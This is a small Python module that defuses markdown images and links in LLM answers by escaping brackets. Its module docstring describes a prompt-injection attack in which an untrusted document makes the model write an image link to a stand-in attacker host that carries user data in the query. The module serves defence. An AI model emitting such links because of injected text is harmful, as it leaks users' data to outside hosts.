"""Markdown from the API that the browser can show without loading anything.

An answer comes from an LLM that read untrusted documents, and an excerpt is document text.
A document can make the model write ``![](https://attacker/?q=<data>)``: the browser loads the
image when it draws the answer and sends the data to that host. A link can also hide its
target behind innocent text.
"""

from __future__ import annotations


def safe_markdown(text: str) -> str:
    """Escape every ``[``: no image, link or link reference definition is left.

    ``![x](url)`` shows as text, ``[x](url)`` shows the text and the URL, and the citation
    ``[1]`` still shows as ``[1]``. A bare URL stays visible, and nothing loads by itself.
    Streamlit already escapes raw HTML (``unsafe_allow_html`` is off).
    """
    return text.replace("\\", "\\\\").replace("[", "\\[")
